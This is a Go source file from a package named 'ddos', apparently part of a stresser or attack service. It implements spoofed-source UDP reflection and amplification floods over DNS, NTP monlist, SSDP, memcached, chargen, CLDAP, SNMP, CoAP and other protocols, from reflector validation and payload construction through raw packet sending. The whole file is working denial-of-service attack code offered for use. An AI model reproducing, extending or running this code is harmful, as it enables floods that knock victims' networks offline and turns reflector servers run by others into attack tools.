package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"net/url"
	"strconv"
	"strings"
)

const maxReflectors = 256

var amplificationPorts = map[string]int{
	"dns_amplification":        53,
	"ntp_amplification":        123,
	"ssdp_amplification":       1900,
	"memcached_amplification":  11211,
	"chargen_amplification":    19,
	"qotd_amplification":       17,
	"tftp_amplification":       69,
	"mdns_amplification":       5353,
	"llmnr_amplification":      5355,
	"portmapper_amplification": 111,
	"cldap_amplification":      389,
	"snmp_amplification":       161,
	"netbios_amplification":    137,
	"coap_amplification":       5683,
}

// IsAmplificationMethod reports methods that send spoofed UDP requests to a
// separate reflector list. Their Target is the victim being represented by the
// spoofed source, not the packet destination.
func IsAmplificationMethod(id string) bool {
	_, ok := amplificationPorts[id]
	return ok
}

func parseReflector(raw string, defaultPort int) (string, net.IP, int, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return "", nil, 0, fmt.Errorf("empty reflector")
	}
	host, portText := "", ""
	if strings.Contains(raw, "://") {
		u, err := url.Parse(raw)
		if err != nil || u.Hostname() == "" {
			return "", nil, 0, fmt.Errorf("invalid reflector URL")
		}
		host, portText = u.Hostname(), u.Port()
	} else {
		if h, p, err := net.SplitHostPort(raw); err == nil {
			host, portText = h, p
		} else if ip := net.ParseIP(strings.Trim(raw, "[]")); ip != nil {
			host = ip.String()
		} else if !strings.Contains(raw, ":") {
			host = raw
		} else {
			return "", nil, 0, fmt.Errorf("invalid reflector %q", raw)
		}
	}
	port := defaultPort
	if portText != "" {
		p, err := strconv.Atoi(portText)
		if err != nil || p < 1 || p > 65535 {
			return "", nil, 0, fmt.Errorf("invalid reflector port")
		}
		port = p
	}
	var ip net.IP
	if lit := net.ParseIP(host); lit != nil {
		ip = lit.To4()
	} else {
		ips, err := net.LookupIP(host)
		if err != nil {
			return "", nil, 0, fmt.Errorf("resolve reflector %q: %w", host, err)
		}
		for _, candidate := range ips {
			if v4 := candidate.To4(); v4 != nil {
				ip = v4
				break
			}
		}
	}
	if ip == nil {
		return "", nil, 0, fmt.Errorf("reflector must resolve to IPv4")
	}
	return net.JoinHostPort(ip.String(), strconv.Itoa(port)), ip, port, nil
}

// ValidateAmplificationRequest normalizes reflectors and verifies that the
// spoof source/range is usable before any packet is sent.
func ValidateAmplificationRequest(req *JobRequest, method string) error {
	port, ok := amplificationPorts[method]
	if !ok {
		return nil
	}
	if len(req.Reflectors) == 0 {
		return fmt.Errorf("%w: amplification requires reflectors", ErrInvalid)
	}
	if len(req.Reflectors) > maxReflectors {
		return fmt.Errorf("%w: too many reflectors (max %d)", ErrInvalid, maxReflectors)
	}
	normalized := make([]string, 0, len(req.Reflectors))
	seen := make(map[string]bool, len(req.Reflectors))
	for _, raw := range req.Reflectors {
		n, _, _, err := parseReflector(raw, port)
		if err != nil {
			return fmt.Errorf("%w: %v", ErrInvalid, err)
		}
		if !seen[n] {
			seen[n] = true
			normalized = append(normalized, n)
		}
	}
	req.Reflectors = normalized
	if strings.TrimSpace(req.SpoofSource) == "" && strings.TrimSpace(req.SpoofRange) == "" {
		return fmt.Errorf("%w: amplification requires spoof_source or spoof_range", ErrInvalid)
	}
	if req.SpoofSource != "" {
		if ip := net.ParseIP(strings.TrimSpace(req.SpoofSource)); ip == nil || ip.To4() == nil {
			return fmt.Errorf("%w: spoof_source must be IPv4", ErrInvalid)
		}
		req.SpoofSource = strings.TrimSpace(req.SpoofSource)
	}
	if req.SpoofRange != "" {
		ip, network, err := net.ParseCIDR(strings.TrimSpace(req.SpoofRange))
		if err != nil || ip.To4() == nil {
			return fmt.Errorf("%w: spoof_range must be an IPv4 CIDR", ErrInvalid)
		}
		ones, bits := network.Mask.Size()
		if bits != 32 || ones < 8 {
			return fmt.Errorf("%w: spoof_range prefix must be /8../32", ErrInvalid)
		}
		req.SpoofRange = network.String()
	}
	// Validate method-specific options before accepting the job. This keeps
	// bad filters/OIDs/CoAP options on the synchronous 400 path instead of
	// creating a job whose workers would fail every packet.
	probe := &job{req: *req}
	if _, err := buildAmplificationPayload(probe); err != nil {
		return fmt.Errorf("%w: %v", ErrInvalid, err)
	}
	return nil
}

func dnsTypeCode(qtype string) uint16 {
	switch strings.ToUpper(strings.TrimSpace(qtype)) {
	case "AAAA":
		return 28
	case "MX":
		return 15
	case "TXT":
		return 16
	case "ANY":
		return 255
	case "PTR":
		return 12
	case "SRV":
		return 33
	default:
		return 1
	}
}

func buildDNSQueryFlags(qname, qtype string, flags uint16, qclass uint16) []byte {
	b := make([]byte, 12)
	var rb [2]byte
	_, _ = rand.Read(rb[:])
	copy(b[0:2], rb[:])
	binary.BigEndian.PutUint16(b[2:4], flags)
	binary.BigEndian.PutUint16(b[4:6], 1)
	for _, label := range strings.Split(strings.TrimSuffix(qname, "."), ".") {
		if label == "" {
			continue
		}
		if len(label) > 63 {
			label = label[:63]
		}
		b = append(b, byte(len(label)))
		b = append(b, label...)
	}
	b = append(b, 0)
	var tail [4]byte
	binary.BigEndian.PutUint16(tail[0:2], dnsTypeCode(qtype))
	binary.BigEndian.PutUint16(tail[2:4], qclass)
	b = append(b, tail[:]...)
	return b
}

func ntpPayload(mode string) ([]byte, error) {
	switch strings.ToLower(strings.TrimSpace(mode)) {
	case "", "monlist":
		// NTP mode 7 MON_GETLIST_1 (monlist). A short request elicits the
		// historically abused multi-packet mode-7 response.
		p := make([]byte, 44)
		p[0] = 0x17
		p[2] = 0x03
		p[3] = 0x2a
		return p, nil
	case "readvar", "mode6":
		// NTP mode 6 READSTAT/READVAR request (version 2), 12-byte control
		// header with opcode 1.
		p := make([]byte, 12)
		p[0] = 0x16
		p[1] = 1
		return p, nil
	default:
		return nil, fmt.Errorf("ntp.mode must be monlist or readvar")
	}
}

func containsCRLF(s string) bool {
	return strings.ContainsAny(s, "\r\n\x00")
}

// buildAmplificationPayload creates the actual UDP request sent to a reflector.
func buildAmplificationPayload(j *job) ([]byte, error) {
	switch j.req.Method {
	case "dns_amplification":
		return buildDNSQueryFlags(optStr(j, "dns", "qname", "example.com"), optStr(j, "dns", "qtype", "A"), 0x0100, 1), nil
	case "mdns_amplification":
		return buildDNSQueryFlags(optStr(j, "mdns", "qname", "_services._dns-sd._udp.local"), optStr(j, "mdns", "qtype", "PTR"), 0, 1), nil
	case "llmnr_amplification":
		return buildDNSQueryFlags(optStr(j, "llmnr", "qname", "wpad"), optStr(j, "llmnr", "qtype", "A"), 0, 1), nil
	case "ntp_amplification":
		return ntpPayload(optStr(j, "ntp", "mode", "monlist"))
	case "ssdp_amplification":
		st := strings.TrimSpace(optStr(j, "ssdp", "st", "ssdp:all"))
		if st == "" || len(st) > 128 || containsCRLF(st) {
			return nil, fmt.Errorf("invalid ssdp.st")
		}
		mx := optInt(j, "ssdp", "mx", 1)
		if mx < 1 {
			mx = 1
		}
		if mx > 120 {
			mx = 120
		}
		return []byte(fmt.Sprintf("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: %d\r\nST: %s\r\nUSER-AGENT: RainCough/1.0 UPnP/1.1\r\n\r\n", mx, st)), nil
	case "memcached_amplification":
		key := strings.TrimSpace(optStr(j, "memcached", "key", "stats"))
		if key == "" {
			key = "stats"
		}
		if len(key) > 64 || containsCRLF(key) || strings.ContainsAny(key, " \t") {
			return nil, fmt.Errorf("invalid memcached.key")
		}
		if key == "stats" {
			return []byte("stats\r\n"), nil
		}
		return []byte("get " + key + "\r\n"), nil
	case "chargen_amplification":
		return []byte("x"), nil
	case "qotd_amplification":
		return []byte("\n"), nil
	case "tftp_amplification":
		filename := strings.TrimSpace(optStr(j, "tftp", "filename", "boot.bin"))
		mode := strings.ToLower(strings.TrimSpace(optStr(j, "tftp", "mode", "octet")))
		if filename == "" || len(filename) > 255 || containsCRLF(filename) {
			return nil, fmt.Errorf("invalid tftp.filename")
		}
		if mode != "octet" && mode != "netascii" && mode != "mail" {
			return nil, fmt.Errorf("tftp.mode must be octet, netascii or mail")
		}
		p := []byte{0, 1}
		p = append(p, filename...)
		p = append(p, 0)
		p = append(p, mode...)
		p = append(p, 0)
		return p, nil
	case "portmapper_amplification":
		program := optInt(j, "portmapper", "program", 100000)
		version := optInt(j, "portmapper", "version", 2)
		proc := optInt(j, "portmapper", "proc", 4)
		if program < 0 || version < 0 || proc < 0 {
			return nil, fmt.Errorf("portmapper numbers must be non-negative")
		}
		p := make([]byte, 40)
		_, _ = rand.Read(p[0:4])
		binary.BigEndian.PutUint32(p[4:8], 0) // CALL
		binary.BigEndian.PutUint32(p[8:12], 2)
		binary.BigEndian.PutUint32(p[12:16], uint32(program))
		binary.BigEndian.PutUint32(p[16:20], uint32(version))
		binary.BigEndian.PutUint32(p[20:24], uint32(proc))
		// AUTH_NULL credential and verifier are zero-initialized (flavor=0,
		// length=0). For proc=4 this is PMAPPROC_DUMP.
		return p, nil
	case "cldap_amplification":
		return buildCLDAPSearchRequest(j)
	case "snmp_amplification":
		return buildSNMPGetBulk(j)
	case "netbios_amplification":
		return buildNetBIOSQuery(j)
	case "coap_amplification":
		return buildCoAPPayload(j)
	default:
		return nil, fmt.Errorf("unsupported amplification method")
	}
}

func sendAmplificationPacket(j *job) (int, error) {
	if len(j.req.Reflectors) == 0 {
		return 0, fmt.Errorf("no reflectors configured")
	}
	payload, err := buildAmplificationPayload(j)
	if err != nil {
		return 0, err
	}
	idx := int(j.sent.Load()) % len(j.req.Reflectors)
	_, dstIP, dstPort, err := parseReflector(j.req.Reflectors[idx], amplificationPorts[j.req.Method])
	if err != nil {
		return 0, err
	}
	src, err := chooseSpoofSource(j.req.SpoofSource, j.req.SpoofRange)
	if err != nil {
		return 0, err
	}
	pkt, err := buildIPv4UDPPacket(src, dstIP, randomSourcePort(), dstPort, payload, randomUDPID())
	if err != nil {
		return 0, err
	}
	if err := sendRawIPv4Full(pkt, dstIP); err != nil {
		return 0, err
	}
	return len(pkt), nil
}
